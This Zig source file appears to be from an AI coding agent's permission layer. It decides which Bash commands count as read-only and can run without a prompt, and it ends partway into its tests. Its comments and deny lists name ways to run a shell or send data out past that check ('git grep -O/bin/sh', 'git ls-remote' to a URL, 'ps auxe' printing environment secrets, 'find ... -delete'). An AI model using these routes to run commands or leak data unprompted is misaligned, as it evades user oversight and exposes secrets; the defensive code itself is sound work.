//! The built-in read-only Bash command set.
//!
//! Documented (permissions, "Read-only commands"): "Claude Code recognizes a
//! built-in set of Bash commands as read-only and runs them without a
//! permission prompt in every mode ... The set includes `ls`, `cat`, `echo`,
//! `pwd`, `head`, `tail`, `grep`, `find`, `wc`, `which`, `diff`, `stat`,
//! `du`, `cd`, and read-only forms of `git`. The set is not configurable; to
//! require a prompt for one of these commands, add an `ask` or `deny` rule
//! for it."
//!
//! zcode had no such set at all: `policy.Policy.classifyTool` priced every
//! `Bash` call at `MEDIUM`, which `default` mode asks about, and an
//! unattended run has nobody to ask -- so a bare `cat seed.txt` was refused
//! unless the settings carried an explicit `Bash` allow rule the documented
//! behaviour does not require. This module is the missing classification.
//!
//! **Where it sits.** This answers a TIER question, not a rule question.
//! `permission_decision.decide` resolves a `deny` rule and an `ask` rule
//! above the tier, so the docs' escape hatch ("add an `ask` or `deny` rule
//! for it") keeps working: a read-only command is LOW, and a LOW call a rule
//! denies is still denied.
//!
//! **Fail closed, everywhere.** The whole value of a built-in auto-approval
//! is that nobody sees the call, so every uncertainty is answered "not read
//! only" (which costs a prompt, never a silent run):
//!
//!   * any separator, output redirect, pipe, subshell, command group or
//!     newline -- the text then does more than its program word says. The one
//!     exception is a single PLAIN INPUT redirect (`cat < seed.txt`), which
//!     the docs route at the `Read` rules rather than out of this set
//!     ("Redirections": "for `< file`, the check covers your `Read` allow and
//!     deny rules and the working directories"), and only when its target is
//!     a resolvable interior relative path -- a glob target or a target after
//!     a `cd` is exactly what the same sentence says still needs approval, and
//!     a `cd` in the command puts a separator in it anyway;
//!   * any substitution or parameter expansion (`$(...)`, `` ` ``, `${x}`,
//!     `$x`), a leading `~`, or an unbalanced quote -- the operand the
//!     command would act on is not knowable from the text;
//!   * a leading environment assignment, which also covers the documented
//!     "writes to special shell variables" case (`PATH=. ls`);
//!   * a program word given by path (`/bin/ls`), which the docs treat as a
//!     different invocation form throughout;
//!   * a `find` with an action that runs, deletes or writes;
//!   * an unquoted glob for the write-capable-flag programs in the set
//!     (`find`, `git`), because the glob could expand to a flag;
//!   * a `git` subcommand not on the read-only list, a writing
//!     sub-subcommand of a two-level one (`git reflog expire`), any `git`
//!     option before the subcommand (`git -C other status` runs in a
//!     directory the text does not name), the `git` options that hand work
//!     to a configured external program, and any short `git` option with a
//!     non-numeric attachment, since git attaches a short option's argument
//!     straight to its letter (`git grep -O/bin/sh`);
//!   * a `which` flag beyond lookup and display;
//!   * a `ps` argument that could act as the `e` option, which prints every
//!     process's environment;
//!   * a command over `MAX_ANALYZABLE_LENGTH` bytes.
//!
//! **Not `repl_commands_parity.isReadOnlyBashCommand`.** That one is a
//! proposal heuristic: it looks at the commands the user already ran in a
//! session and decides which are worth OFFERING as allow rules, so a loose
//! answer costs a suggestion the user then reads. Its list is prefix-matched
//! and carries `env`, `git branch` and `git remote`, which means it says yes
//! to `git branch -d topic` and `git remote add origin x`. Nothing may
//! auto-approve on that answer, so this module does not reuse it, and the two
//! must not be merged in the other direction either.
//!
//! A deep, pure module: pure over `command`, no allocator, no IO, no env. It
//! imports `bash_ast` for the one quote- and escape-aware scanner the tree
//! already has -- `hasUnquotedShellControl` for the control vocabulary and
//! `pieces` for the words around it -- rather than growing a second splitter.

const std = @import("std");
const bash_ast = @import("bash_ast.zig");

/// Documented (permissions, "Read-only commands"): "Commands longer than
/// 10,000 characters always prompt because they exceed what the analysis
/// parses."
pub const MAX_ANALYZABLE_LENGTH: usize = 10_000;

/// The programs in the built-in set. One enum rather than a flat name list
/// because most of them need their own argument check.
const Program = enum {
    ls,
    cat,
    echo,
    pwd,
    head,
    tail,
    grep,
    find,
    wc,
    which,
    diff,
    stat,
    du,
    cd,
    git,
    ps,

    /// Programs whose flags can write or exec, so an unquoted glob that
    /// could expand into one of those flags needs approval. Documented
    /// (permissions, "Read-only commands"): "commands with write-capable or
    /// exec-capable flags, such as `find`, `sort`, `sed`, and `git`, prompt
    /// when an unquoted glob is present ... Commands such as `ls *.ts` and
    /// `head src/*.py` run without a prompt despite the unquoted glob."
    /// (`sort` and `sed` are not in this set at all, so they never get here.)
    fn globIsSensitive(self: Program) bool {
        return switch (self) {
            .find, .git => true,
            else => false,
        };
    }
};

const NAMES = [_]struct { name: []const u8, program: Program }{
    .{ .name = "ls", .program = .ls },
    .{ .name = "cat", .program = .cat },
    .{ .name = "echo", .program = .echo },
    .{ .name = "pwd", .program = .pwd },
    .{ .name = "head", .program = .head },
    .{ .name = "tail", .program = .tail },
    .{ .name = "grep", .program = .grep },
    .{ .name = "find", .program = .find },
    .{ .name = "wc", .program = .wc },
    .{ .name = "which", .program = .which },
    .{ .name = "diff", .program = .diff },
    .{ .name = "stat", .program = .stat },
    .{ .name = "du", .program = .du },
    .{ .name = "cd", .program = .cd },
    .{ .name = "git", .program = .git },
    // Named by the carve-out list rather than the headline set: "`ps` prompts
    // when one of its arguments could act as the `e` option ... `ps aux` and
    // `ps -ef` run without a prompt." A command the docs describe as running
    // without a prompt is in the set, whichever sentence names it.
    .{ .name = "ps", .program = .ps },
};

/// `find` primaries that run a command, delete a file or write a file.
/// Documented (permissions, "Exec wrappers and `find` actions"): "`find`:
/// with an action that runs commands, deletes files, or writes files, such as
/// `-exec`, `-delete`, `-rm`, or `-fprint`, or with `-files0-from`, which
/// takes the paths to search from a file".
const FIND_UNSAFE_ACTIONS = [_][]const u8{
    "-delete",
    "-rm",
    "-files0-from",
};

/// Prefixes covering the whole `-exec`/`-ok`/`-fprint`/`-fls` families
/// (`-exec`, `-execdir`, `-ok`, `-okdir`, `-fprint`, `-fprint0`, `-fprintf`,
/// `-fls`).
const FIND_UNSAFE_ACTION_PREFIXES = [_][]const u8{
    "-exec",
    "-ok",
    "-fprint",
    "-fls",
};

/// One `git` subcommand that only reads.
const GitSubcommand = struct {
    name: []const u8,
    /// When non-null, this is a TWO-LEVEL subcommand: its first non-flag word
    /// picks a different command again, and only these pick a reading one.
    /// Without this, every word after the subcommand was waved through, so
    /// `git reflog expire --expire=now --all` -- which destroys the reflog,
    /// the recovery path for a bad reset or rebase -- classified read-only
    /// and ran with no prompt in any mode.
    ///
    /// Fails closed on a word that is neither a listed sub-subcommand nor a
    /// flag, because the text alone cannot tell a sub-subcommand from an
    /// operand: `git reflog HEAD` is a read, and costs a prompt. Any future
    /// two-level subcommand added to the list below needs this field for the
    /// same reason.
    sub_read_only: ?[]const []const u8 = null,
};

/// `git` subcommands that only read. Deliberately short: a subcommand is on
/// this list only when none of its ordinary forms writes the repository, the
/// index or the filesystem. `branch`, `tag`, `remote`, `config` and `stash`
/// are all absent because each has a deleting or writing form spelled with
/// nothing but a flag (`git branch -d`, `git tag -d`, `git remote add`,
/// `git config x y`).
const GIT_READ_ONLY_SUBCOMMANDS = [_]GitSubcommand{
    .{ .name = "status" },
    .{ .name = "log" },
    .{ .name = "diff" },
    .{ .name = "diff-files" },
    .{ .name = "diff-index" },
    .{ .name = "diff-tree" },
    .{ .name = "show" },
    .{ .name = "blame" },
    .{ .name = "shortlog" },
    .{ .name = "whatchanged" },
    .{ .name = "describe" },
    .{ .name = "rev-parse" },
    .{ .name = "rev-list" },
    .{ .name = "ls-files" },
    .{ .name = "ls-tree" },
    .{ .name = "ls-remote" },
    .{ .name = "show-ref" },
    .{ .name = "cat-file" },
    .{ .name = "count-objects" },
    .{ .name = "grep" },
    // `expire`, `delete` and `drop` all rewrite or destroy the reflog.
    .{ .name = "reflog", .sub_read_only = &.{ "show", "exists" } },
    .{ .name = "var" },
    .{ .name = "version" },
};

/// `git` options that hand the work to a program named somewhere other than
/// the command text: a diff or textconv driver out of the repository's own
/// config, a transport helper, an extra `-c` config override, or an output
/// file. A read-only subcommand carrying one of these is not read-only.
///
/// This list is a denylist, and a denylist of long spellings only -- the short
/// spellings are handled the other way round, by `acceptGitShortOption`, after
/// `git grep -O/bin/sh` got through here by spelling `--open-files-in-pager`
/// the way git's own synopsis does.
const GIT_UNSAFE_OPTIONS = [_][]const u8{
    "-c",
    "--config-env",
    "--ext-diff",
    "--textconv",
    // `git cat-file --filters` runs the repository's configured clean or
    // smudge program -- same class as `--textconv`.
    "--filters",
    "--exec",
    "--exec-path",
    "--upload-pack",
    "--receive-pack",
    "--output",
    "--output-indicator-new",
    "--open-files-in-pager",
    "--no-index",
};

/// Prefixes for the `=`-joined forms of the same options.
const GIT_UNSAFE_OPTION_PREFIXES = [_][]const u8{
    "--config-env=",
    "--exec=",
    "--exec-path=",
    "--upload-pack=",
    "--receive-pack=",
    "--output=",
    "--open-files-in-pager=",
};

/// Short `git` option letters that name a program or a file to write, in any
/// subcommand that has them:
///
///   * `-O` is `--open-files-in-pager[=<pager>]` for `git grep` -- an
///     arbitrary program -- and `--orderfile` for the diff family;
///   * `-o` is the output-file spelling across git (`git archive -o`,
///     `git format-patch -o`), so no read-only form needs it;
///   * `-c` is the per-command config override already denied above; the
///     letter closes the clustered spelling too.
const GIT_UNSAFE_SHORT_LETTERS = "Ooc";

/// `which` flags that only look a name up or change how the answer is
/// printed. Documented (permissions, "Read-only commands"): "`which` prompts
/// when it passes a flag such as `-i`/`--read-alias` or `--read-functions`.
/// `which node` and `which -a node` run without a prompt."
const WHICH_SAFE_FLAGS = [_][]const u8{
    "-a",
    "--all",
    "-s",
    "--skip-alias",
    "--skip-functions",
};

/// Is `command` a single command from the built-in read-only set?
///
/// False for anything this module is not certain about; see the module doc
/// comment for the list.
pub fn isReadOnly(command: []const u8) bool {
    const trimmed = std.mem.trim(u8, command, " \t\r\n");
    if (trimmed.len == 0) return false;
    if (trimmed.len > MAX_ANALYZABLE_LENGTH) return false;

    // One simple command, and nothing around it but at most a plain input
    // redirect. `hasUnquotedShellControl` is the tree's single quote- and
    // escape-aware scan for the separator and redirection vocabulary;
    // `structure` adds the bracketed constructs and the unbalanced-quote
    // sentinel it does not cover.
    if (bash_ast.hasUnquotedShellControl(trimmed) and
        !redirectsAreReadableInput(trimmed)) return false;
    const structure = bash_ast.structure(trimmed);
    if (structure.parse_aborted or structure.has_pipeline or
        structure.has_subshell or structure.has_command_group) return false;

    var it = bash_ast.pieces(trimmed);
    const first = it.next() orelse return false;
    if (first.kind != .word) return false;
    if (literalWord(first.text) == null) return false;
    const program = programNamed(first.text) orelse return false;

    var state = ArgState{ .program = program };
    var redirects: usize = 0;
    while (it.next()) |piece| {
        switch (piece.kind) {
            // A separator means the text does more than this program word
            // says. `hasUnquotedShellControl` already refused every form of
            // it; this is a second, independent guard on the same thing.
            .separator => return false,
            // A redirect, judged here as well as by the gate above so the
            // carve-out holds whichever route reached this loop. Its target
            // is consumed rather than handed to the program's own argument
            // scan, which would read a path as an operand.
            .redirect => {
                const target = it.next() orelse return false;
                if (target.kind != .word) return false;
                // A redirect to `/dev/null` names no file and no directory,
                // so it neither adds a target to check nor depends on where
                // the command runs. It does not count against the
                // single-input-redirect budget for the same reason.
                if (isNullDeviceRedirect(piece.text, target.text)) continue;
                redirects += 1;
                if (redirects > 1) return false;
                if (!isPlainInputRedirect(piece.text)) return false;
                if (!inputRedirectTargetIsReadable(target.text)) return false;
            },
            .word => if (!state.accept(piece.text)) return false,
        }
    }
    if (it.aborted()) return false;
    return state.complete();
}

/// Is `operator` a plain input redirect -- `<` or its explicit `0<` spelling?
///
/// Not `<<` or `<<<` (inline data, not a path), not `<&` (a file-descriptor
/// duplication), and not any output direction.
fn isPlainInputRedirect(operator: []const u8) bool {
    return std.mem.eql(u8, operator, "<") or std.mem.eql(u8, operator, "0<");
}

/// Is every top-level redirect in `command` one the read-only set tolerates --
/// a single plain input redirect whose target this module can resolve, or any
/// number of redirects to `/dev/null`?
///
/// The gate in front of `isReadOnly`'s piece loop, so a command that
/// `hasUnquotedShellControl` flags only for such a redirect still reaches
/// it. Says nothing about separators: a command carrying one of those passes
/// here and the piece loop refuses it, which is the fail-closed order.
fn redirectsAreReadableInput(command: []const u8) bool {
    var it = bash_ast.pieces(command);
    var count: usize = 0;
    var null_targets: usize = 0;
    while (it.next()) |piece| {
        if (piece.kind != .redirect) continue;
        const target = it.next() orelse return false;
        if (target.kind != .word) return false;
        if (isNullDeviceRedirect(piece.text, target.text)) {
            null_targets += 1;
            continue;
        }
        count += 1;
        if (count > 1) return false;
        if (!isPlainInputRedirect(piece.text)) return false;
        if (!inputRedirectTargetIsReadable(target.text)) return false;
    }
    if (it.aborted()) return false;
    return count > 0 or null_targets > 0;
}

/// Is `operator target` a redirect to the null device?
///
/// Documented (permissions, "Read-only commands"): "`cd` with a redirect:
/// prompts when Claude Code can't determine which directory the redirect
/// target resolves against after the `cd` runs. A command whose only redirect
/// target is `/dev/null`, such as `cd app; grep -r pattern . 2>/dev/null`,
/// doesn't prompt, because `/dev/null` doesn't depend on the working
/// directory." And (permissions, "Redirections"): "Targets with no file
/// behind them aren't checked: `/dev/null`, ...".
///
/// `/dev/null` EXACTLY, and only as a literal word: not a prefix match on
/// `/dev/`, so `/dev/sda` is still a real file and still takes the command
/// out of the set; not an expansion or a glob, which the shell resolves at
/// run time to something this module never saw. `<<`/`<<<` is inline data
/// whose delimiter happens to read as a path, and `>&`/`<&` is a descriptor
/// duplication, so neither spelling is a redirect to a device at all.
fn isNullDeviceRedirect(operator: []const u8, target: []const u8) bool {
    if (std.mem.indexOf(u8, operator, "<<") != null) return false;
    if (std.mem.endsWith(u8, operator, "&")) return false;
    const literal = literalWord(target) orelse return false;
    return std.mem.eql(u8, literal, "/dev/null");
}

/// May an input redirect from `word` stay inside the read-only set?
///
/// Documented (permissions, "Redirections"): "Input redirects: for `< file`,
/// the check covers your `Read` allow and deny rules and the working
/// directories. A target outside the working directories needs your approval
/// unless an allow rule covers it. A target that contains a glob pattern, or a
/// relative path that follows a `cd` in the same command, needs your approval
/// even when an allow rule covers it."
///
/// So the TIER question this module answers is only whether the target is a
/// path it can name: a plainly interior relative path is one, and the `Read`
/// rules then decide it in `bash_segment_permission.evaluateFileAccess`. A
/// glob, an absolute path, a `~`, an expansion or a `..` component is not, and
/// a `cd` in the same command puts a separator in it, which the piece loop
/// refuses on its own.
fn inputRedirectTargetIsReadable(word: []const u8) bool {
    const literal = literalWord(word) orelse return false;
    return isInteriorRelativePath(literal);
}

/// Is `literal` a plainly INTERIOR relative path -- one whose text alone is
/// enough to know it does not leave the directory the command runs in?
///
/// No allocator and no cwd here, so "interior" can only mean: relative, with
/// no glob to expand and no `..` to climb. Shared by the `cd` operand check
/// and the input-redirect target check, which ask the same question.
fn isInteriorRelativePath(literal: []const u8) bool {
    if (literal.len == 0) return false;
    if (literal[0] == '/') return false;
    if (hasGlobChar(literal)) return false;
    var parts = std.mem.tokenizeAny(u8, literal, "/");
    while (parts.next()) |part| {
        if (std.mem.eql(u8, part, "..")) return false;
    }
    return true;
}

/// Is `command` a `cd` whose target resolves to the directory it already runs
/// in -- `cd .`, `cd ./`, `cd ./.`?
///
/// Documented (permissions, "Read-only commands"): "**`cd` with `git`**:
/// prompts when the `cd` changes into a different directory, since running
/// `git` in a new directory can execute that directory's hooks. A `cd` whose
/// target resolves to the current working directory is a no-op and doesn't
/// trigger the prompt." `bash_segment_permission.evaluate` asks this to tell
/// the no-op apart from the directory change its guard is about.
///
/// Fails closed on everything else, which is the direction that keeps the
/// guard: a bare `cd` goes to `$HOME`, `cd -` to `$OLDPWD`, and a target this
/// module cannot read literally (`cd $PWD`, `cd "$(pwd)"`) might resolve
/// anywhere. Only the spellings whose own text says "here" qualify.
pub fn isNoOpCdCommand(command: []const u8) bool {
    const trimmed = std.mem.trim(u8, command, " \t\r\n");
    if (trimmed.len == 0) return false;
    if (trimmed.len > MAX_ANALYZABLE_LENGTH) return false;

    var it = bash_ast.pieces(trimmed);
    const first = it.next() orelse return false;
    if (first.kind != .word) return false;
    if ((programNamed(first.text) orelse return false) != .cd) return false;

    var target: ?[]const u8 = null;
    while (it.next()) |piece| {
        if (piece.kind != .word) return false;
        const literal = literalWord(piece.text) orelse return false;
        if (literal.len == 0) continue;
        if (target != null) return false;
        target = literal;
    }
    if (it.aborted()) return false;
    return pathIsCurrentDirectory(target orelse return false);
}

/// Does `literal` name the directory the command already runs in? True only
/// for a relative path made entirely of `.` components.
fn pathIsCurrentDirectory(literal: []const u8) bool {
    if (literal.len == 0 or literal[0] == '/') return false;
    var parts = std.mem.tokenizeAny(u8, literal, "/");
    var saw_component = false;
    while (parts.next()) |part| {
        if (!std.mem.eql(u8, part, ".")) return false;
        saw_component = true;
    }
    return saw_component;
}

fn programNamed(word: []const u8) ?Program {
    const literal = literalWord(word) orelse return null;
    // A program named by path is a different invocation form the docs never
    // promise a rule or the built-in set covers.
    if (std.mem.indexOfScalar(u8, literal, '/') != null) return null;
    for (NAMES) |entry| {
        if (std.mem.eql(u8, literal, entry.name)) return entry.program;
    }
    return null;
}

/// The literal text of a word, or null when the shell would produce
/// something the text does not say.
///
/// Null for an expansion or substitution (`$x`, `${x}`, `$(x)`, `` `x` ``), a
/// brace expansion (`{a,b}.txt`), a process substitution (`<(x)`, which
/// `bash_ast.pieces` hands back as one WORD, not a redirect), a leading `~`, a
/// backslash escape, and any quoting other than one pair of quotes around the
/// whole word. That last restriction is what keeps a flag check honest:
/// `find . -dele''te` must not read as an unrecognised operand.
fn literalWord(word: []const u8) ?[]const u8 {
    if (word.len == 0) return null;
    if (word[0] == '~') return null;
    const inner = if (word.len >= 2 and
        ((word[0] == '"' and word[word.len - 1] == '"') or
            (word[0] == '\'' and word[word.len - 1] == '\'')))
        word[1 .. word.len - 1]
    else
        word;
    for (inner) |c| {
        switch (c) {
            '$', '`', '\'', '"', '\\', '(', ')', '{', '}' => return null,
            else => {},
        }
    }
    return inner;
}

/// Was `word` written with its glob characters quoted?
fn globIsQuoted(word: []const u8) bool {
    return word.len >= 2 and
        ((word[0] == '"' and word[word.len - 1] == '"') or
            (word[0] == '\'' and word[word.len - 1] == '\''));
}

fn hasGlobChar(text: []const u8) bool {
    return std.mem.indexOfAny(u8, text, "*?[") != null;
}

/// Per-program argument scan, carried across the words of one command.
const ArgState = struct {
    program: Program,
    /// `git`: the read-only subcommand, once seen.
    git_subcommand: ?*const GitSubcommand = null,
    /// `git`: whether the sub-subcommand word of a two-level subcommand has
    /// already been judged, so the words after it read as operands.
    git_sub_judged: bool = false,
    /// `cd`: how many operands it has been given.
    cd_operands: usize = 0,
    /// `ps`: whether a BSD-style (dashless) option cluster has been seen.
    ps_saw_bsd_cluster: bool = false,
    /// `ps`: whether a dashed short-option word carrying an `e` has been seen.
    ps_saw_dashed_e: bool = false,

    fn accept(self: *ArgState, word: []const u8) bool {
        const literal = literalWord(word) orelse return false;
        if (literal.len == 0) return true;

        if (self.program.globIsSensitive() and hasGlobChar(literal) and !globIsQuoted(word)) {
            return false;
        }

        return switch (self.program) {
            .find => acceptFindArg(literal),
            .which => acceptWhichArg(literal),
            .git => self.acceptGitArg(literal),
            .cd => self.acceptCdArg(literal),
            .ps => self.acceptPsArg(literal),
            // The rest read their operands and print; none of their flags
            // writes a file or runs a program.
            .ls, .cat, .echo, .pwd, .head, .tail, .grep, .wc, .diff, .stat, .du => true,
        };
    }

    /// Anything still outstanding once the words run out.
    fn complete(self: *const ArgState) bool {
        // `git` with no subcommand prints usage, but an unbounded `git` is
        // not something to auto-approve on the strength of that.
        if (self.program == .git and self.git_subcommand == null) return false;
        // `ps aux -e`: the dash makes `-e` the UNIX "every process" option on
        // its own, but next to a BSD-style cluster it can act as the BSD `e`
        // instead. Decided here rather than word-by-word so the two words
        // count in either order.
        if (self.program == .ps and self.ps_saw_bsd_cluster and self.ps_saw_dashed_e) return false;
        return true;
    }

    /// Documented (permissions, "Read-only commands"): "**`ps` that could
    /// print environment variables**: `ps` prompts when one of its arguments
    /// could act as the `e` option, such as in `ps auxe` or `ps aux -e`,
    /// because that option prints process environment variables. `ps aux` and
    /// `ps -ef` run without a prompt."
    ///
    /// Lowercase `e` means "print the environment" only in BSD syntax, which
    /// is why `ps -ef` -- where `-e` is the UNIX "select every process"
    /// option -- stays read-only while `ps auxe` does not. The two syntaxes
    /// are told apart the only way the text allows: by the leading dash.
    ///
    /// `E` is the SAME option under a different letter, and it is NOT
    /// syntax-dependent: macOS `ps(1)` documents `-E` as "Display the
    /// environment as well" and the dashless BSD clusters take `E` too, while
    /// no `ps` gives `-E` a second, harmless meaning the way it does `-e`. So
    /// an `E` refuses on sight, in either syntax, with no BSD cluster needed
    /// next to it. `ps -E`, `ps aux -E` and `ps auxE` all print every
    /// readable process's environment variables -- API keys and tokens
    /// included -- which is the exact hazard the carve-out names.
    ///
    /// The one knowingly accepted gap: on macOS `ps(1)` also says `-e` is
    /// "Same as -E", so the `ps -ef` the quoted text calls promptless does
    /// dump environments there. It stays promptless anyway, because the
    /// documented contract names that spelling as one that runs; the letter
    /// the docs reason about is the BSD `e`, and a rule set that is the same
    /// file in both CLIs may not prompt where the contract says it does not.
    ///
    /// Fails closed on a dashless word that is not an option cluster at all,
    /// such as the value of a preceding `-o` (`ps -o etime`): the text cannot
    /// tell an option cluster from an option's argument, and the cheap half of
    /// that trade is a prompt for a listing that would have run.
    fn acceptPsArg(self: *ArgState, literal: []const u8) bool {
        if (literal[0] != '-') {
            // A BSD-style cluster: every letter is an option of its own.
            if (std.mem.indexOfAny(u8, literal, "eE") != null) return false;
            self.ps_saw_bsd_cluster = true;
            return true;
        }
        // A long option names a whole word, not a letter cluster, and no `ps`
        // long option is the BSD `e`.
        if (std.mem.startsWith(u8, literal, "--")) return true;
        if (std.mem.indexOfScalar(u8, literal[1..], 'E') != null) return false;
        if (std.mem.indexOfScalar(u8, literal[1..], 'e') != null) self.ps_saw_dashed_e = true;
        return true;
    }

    fn acceptGitArg(self: *ArgState, literal: []const u8) bool {
        if (literal[0] == '-') {
            // An option BEFORE the subcommand reaches `git` itself: `-C`,
            // `--git-dir` and `--work-tree` all move the repository the
            // command runs against, which the read-only judgement was made
            // about.
            if (self.git_subcommand == null) return false;
            for (GIT_UNSAFE_OPTIONS) |opt| {
                if (std.mem.eql(u8, literal, opt)) return false;
            }
            for (GIT_UNSAFE_OPTION_PREFIXES) |prefix| {
                if (std.mem.startsWith(u8, literal, prefix)) return false;
            }
            if (literal.len >= 2 and literal[1] != '-') {
                // `git ls-remote -u <exec>` is `--upload-pack=<exec>` by its
                // short name, and runs `<exec>`. Elsewhere `-u` is the patch
                // or untracked-files flag, so the letter is refused here only.
                if (std.mem.eql(u8, self.git_subcommand.?.name, "ls-remote") and literal[1] == 'u') return false;
                return acceptGitShortOption(literal);
            }
            return !abbreviatesUnsafeGitOption(literal);
        }
        const sub = self.git_subcommand orelse {
            for (&GIT_READ_ONLY_SUBCOMMANDS) |*candidate| {
                if (std.mem.eql(u8, literal, candidate.name)) {
                    self.git_subcommand = candidate;
                    return true;
                }
            }
            return false;
        };
        // A two-level subcommand: the first word after it picks the command,
        // and only a listed one reads.
        if (sub.sub_read_only) |read_only_subs| {
            if (self.git_sub_judged) return true;
            self.git_sub_judged = true;
            for (read_only_subs) |name| {
                if (std.mem.eql(u8, literal, name)) return true;
            }
            return false;
        }
        if (std.mem.eql(u8, sub.name, "ls-remote")) return isConfiguredRemoteName(literal);
        return true;
    }

    fn acceptCdArg(self: *ArgState, literal: []const u8) bool {
        // `cd -` returns to `$OLDPWD`, a directory the text does not name.
        if (literal[0] == '-') return false;
        self.cd_operands += 1;
        if (self.cd_operands > 1) return false;
        // Documented (permissions, "Read-only commands"): "A `cd` into a path
        // inside your working directory or an additional directory is also
        // read-only". An absolute path or a `..` component can leave it, and
        // this module has no cwd to resolve against, so only a plainly
        // interior relative path qualifies.
        return isInteriorRelativePath(literal);
    }
};

/// Is `literal` a long option git could complete to an unsafe one?
///
/// git's `parse-options` takes any unambiguous prefix of a long option, so
/// `git grep --open-fi=sh needle` runs `sh` exactly as the full spelling does,
/// and a list of full spellings alone never sees it. Ambiguity depends on the
/// subcommand's own option table, which is not modelled here: every prefix is
/// refused, and an ambiguous one costs a prompt for a command git would have
/// rejected anyway.
fn abbreviatesUnsafeGitOption(literal: []const u8) bool {
    const end = std.mem.indexOfScalar(u8, literal, '=') orelse literal.len;
    const name = literal[0..end];
    // `--` on its own ends the options.
    if (name.len <= 2) return false;
    // An exact option name wins over completion in git, and `--text` (treat
    // every file as text) is one that happens to prefix `--textconv`.
    if (std.mem.eql(u8, name, "--text")) return false;
    for (GIT_UNSAFE_OPTIONS) |opt| {
        if (std.mem.startsWith(u8, opt, name)) return true;
    }
    return false;
}

/// May `git ls-remote` be given `literal` without a prompt?
///
/// Its operand may be a URL, and then the command is a request to a host the
/// model picked, with whatever the model put in the path: a way to send data
/// out that no `WebFetch` rule sees. Only the plain name of a remote the
/// repository already has, or a plain ref pattern after it, stays silent.
fn isConfiguredRemoteName(literal: []const u8) bool {
    for (literal) |c| {
        if (!std.ascii.isAlphanumeric(c) and c != '-' and c != '_') return false;
    }
    return true;
}

/// A short `git` option, seen after the subcommand.
///
/// An allowlist, not a denylist, because git's `parse-options` attaches a
/// short option's argument straight to its letter and lets letters cluster, so
/// a flag and the program it hands the work to arrive as ONE word:
/// `git grep -O/bin/sh needle` runs `/bin/sh`, and `git grep -nO/bin/sh` hides
/// it behind a cluster. Neither the long-spelling denylist above nor the `/`
/// guard in `programNamed` -- which only looks at the program word -- sees it.
///
/// So: the leading letter must not name a program or an output file, and an
/// attachment is analyzable only when it is all digits (`-n5`, `-U3`, `-B2`),
/// since a number cannot name one. Anything else attached costs a prompt
/// (`git log -Sneedle`; the separated `git log -S needle` still runs), which is
/// the cheap half of the trade -- and the next git option spelled this way
/// fails closed without anyone remembering to list it.
fn acceptGitShortOption(literal: []const u8) bool {
    if (std.mem.indexOfScalar(u8, GIT_UNSAFE_SHORT_LETTERS, literal[1]) != null) return false;
    for (literal[2..]) |c| {
        if (!std.ascii.isDigit(c)) return false;
    }
    return true;
}

fn acceptFindArg(literal: []const u8) bool {
    if (literal[0] != '-') return true;
    return !isFindUnsafeAction(literal);
}

/// Is `literal` one of the `find` primaries that runs a command, deletes a
/// file or writes a file?
fn isFindUnsafeAction(literal: []const u8) bool {
    for (FIND_UNSAFE_ACTIONS) |action| {
        if (std.mem.eql(u8, literal, action)) return true;
    }
    for (FIND_UNSAFE_ACTION_PREFIXES) |prefix| {
        if (std.mem.startsWith(u8, literal, prefix)) return true;
    }
    return false;
}

/// Is `command` a `find` invocation carrying one of those actions?
///
/// Documented (permissions, "Exec wrappers and `find` actions"): "A prefix
/// rule like `Bash(watch *)` or `Bash(find *)` can't auto-approve the
/// following commands, so in Manual mode they prompt ... `find`: with an
/// action that runs commands, deletes files, or writes files, such as
/// `-exec`, `-delete`, `-rm`, or `-fprint`, or with `-files0-from`".
///
/// `isReadOnly` already refuses such a find, but that only decides whether
/// the built-in read-only set covers it -- a session with an explicit
/// `Bash(find:*)` allow rule never reaches that branch, and a plain prefix
/// match handed `find victim -type f -delete` a pre-approval nobody granted.
/// `core/permission_rules.zig` asks this on the allow path so the prefix rule
/// stops short of exactly the commands the documentation says it cannot
/// cover.
///
/// Reads the command's own words through `bash_ast.pieces`, so an action
/// inside quotes or a command substitution is not mistaken for this
/// command's. Fails CLOSED on a command the scanner could not finish.
pub fn findActionNeedsApproval(command: []const u8) bool {
    var it = bash_ast.pieces(command);
    var first_word = true;
    var is_find = false;
    while (it.next()) |piece| {
        switch (piece.kind) {
            .separator => {
                // A new simple command starts: re-read its program word.
                first_word = true;
                is_find = false;
            },
            .redirect => {},
            .word => {
                if (first_word) {
                    first_word = false;
                    is_find = if (programNamed(piece.text)) |p| p == .find else false;
                    continue;
                }
                if (!is_find) continue;
                // An operand the text does not fully determine could BE one
                // of the actions, which is the documented reason an unquoted
                // glob next to `find` needs approval: "commands with
                // write-capable or exec-capable flags, such as `find`, ...
                // prompt when an unquoted glob is present, because the glob
                // could expand to a flag like `-delete`."
                const literal = literalWord(piece.text) orelse return true;
                if (hasGlobChar(literal) and !globIsQuoted(piece.text)) return true;
                if (literal.len > 1 and literal[0] == '-' and isFindUnsafeAction(literal)) return true;
            },
        }
    }
    // An unparseable command hides the rest of its words.
    if (it.aborted() and std.mem.indexOf(u8, command, "find") != null) return true;
    return false;
}

fn acceptWhichArg(literal: []const u8) bool {
    if (literal[0] != '-') return true;
    for (WHICH_SAFE_FLAGS) |flag| {
        if (std.mem.eql(u8, literal, flag)) return true;
    }
    return false;
}

const testing = std.testing;

test "bash_read_only: the documented set runs without a rule" {
    for ([_][]const u8{
        "ls",
        "ls -la src",
        "ls *.ts",
        "cat seed.txt",
        "echo hello",
        "pwd",
        "head -n 20 README.md",
        "head src/*.py",
        "tail -n 5 log.txt",
        "grep -rn needle src",
        "find . -name '*.zig'",
        "wc -l src/main.zig",
        "which node",
        "which -a node",
        "diff a.txt b.txt",
        "stat src/main.zig",
        "du -sh src",
        "cd packages/api",
        "git status",
        "git status --short",
        "git log --oneline -n 5",
        "git diff HEAD~1",
        "git show abc123",
        "git rev-parse --abbrev-ref HEAD",
        "git grep -n 'pub fn main'",
    }) |command| {
        testing.expect(isReadOnly(command)) catch |err| {
            std.debug.print("expected read-only: {s}\n", .{command});
            return err;
        };
    }
}

test "bash_read_only: anything outside the set needs approval" {
    for ([_][]const u8{
        "",
        "   ",
        "mkdir nice-wrapped",
        "rm -rf build",
        "touch f",
        "sed -i s/a/b/ f",
        "sort -o out in",
        "command -v mkdir",
        "command mkdir cmd-wrapped",
        "nice mkdir nice-wrapped",
        // A path invocation is a different form throughout the docs.
        "/bin/ls",
        "/usr/bin/cat seed.txt",
    }) |command| {
        testing.expect(!isReadOnly(command)) catch |err| {
            std.debug.print("expected NOT read-only: {s}\n", .{command});
            return err;
        };
    }
}

test "bash_read_only: shell control around a read-only program fails closed" {
